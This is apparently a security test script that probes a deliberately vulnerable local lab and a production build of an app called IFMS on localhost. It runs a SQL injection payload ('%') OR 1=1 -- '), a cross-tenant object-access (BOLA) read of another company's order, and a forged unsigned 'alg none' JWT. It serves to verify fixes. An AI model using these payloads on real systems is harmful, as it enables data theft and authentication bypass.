// Ad-hoc verification of the vulnerable lab (:8081) vs production (:8080).
import { createClient } from "@connectrpc/connect";
import { createGrpcWebTransport } from "@connectrpc/connect-web";
import { AuthService } from "../../../frontend/src/gen/ifms/v1/auth_pb.ts";
import { ProductService } from "../../../frontend/src/gen/ifms/v1/catalog_pb.ts";
import { OrderService } from "../../../frontend/src/gen/ifms/v1/orders_pb.ts";
import { Code, ConnectError } from "@connectrpc/connect";

const PW = process.env.IFMS_DEMO_PASSWORD;
function clients(base, token) {
  const t = createGrpcWebTransport({ baseUrl: base, useBinaryFormat: true,
    interceptors: token ? [(n) => async (r) => { r.header.set("Authorization", `Bearer ${token}`); return n(r); }] : [] });
  return { auth: createClient(AuthService, t), products: createClient(ProductService, t), orders: createClient(OrderService, t) };
}
async function login(base, email) {
  const res = await clients(base).auth.login({ email, password: PW });
  return res.accessToken;
}

for (const base of ["http://127.0.0.1:8081", "http://127.0.0.1:8080"]) {
  const label = base.endsWith("8081") ? "LAB " : "PROD";
  const tokenA = await login(base, "admin_a@ifms.local");
  const cA = clients(base, tokenA);
  // Company B reference ids via B's own session
  const tokenB = await login(base, "admin_b@ifms.local");
  const cB = clients(base, tokenB);
  const bProducts = await cB.products.listProducts({});
  const bOrders = await cB.orders.listOrders({});
  const bOrderId = bOrders.orders[0].id;

  // EXP-01 SQLi: A searches with a payload that closes the paren and comments the rest
  const payload = "%') OR 1=1 -- ";
  let sqli;
  try {
    const r = await cA.products.listProducts({ query: payload });
    const skus = r.products.map((p) => p.sku);
    sqli = `${r.products.length} rows, foreign(B-) visible = ${skus.some((s) => s.startsWith("B-"))}`;
  } catch (e) { sqli = Code[ConnectError.from(e).code]; }
  console.log(`${label} EXP-01 SQLi: ${sqli}`);

  // EXP-05 BOLA: A reads B's order by id
  let bola;
  try { const o = await cA.orders.getOrder({ id: bOrderId }); bola = `OK number=${o.order.orderNumber}`; }
  catch (e) { bola = Code[ConnectError.from(e).code]; }
  console.log(`${label} EXP-05 BOLA: A reads B order -> ${bola}`);

  // EXP-06 JWT: forged unsigned token with A's sub
  const subA = JSON.parse(Buffer.from(tokenA.split(".")[1], "base64url")).sub;
  const b64 = (o) => Buffer.from(JSON.stringify(o)).toString("base64url");
  const now = Math.floor(Date.now() / 1000);
  const forged = `${b64({ alg: "none", typ: "JWT" })}.${b64({ sub: subA, iss: "ifms-backend", aud: "ifms-web", exp: now + 600, iat: now, jti: "00000000-0000-0000-0000-000000000000" })}.`;
  let jwt;
  try { const me = await clients(base, forged).auth.whoAmI({}); jwt = `OK role=${me.user.role}`; }
  catch (e) { jwt = Code[ConnectError.from(e).code]; }
  console.log(`${label} EXP-06 JWT: forged token -> ${jwt}`);
  console.log(`${label} bProducts=${bProducts.products.length}\n`);
}
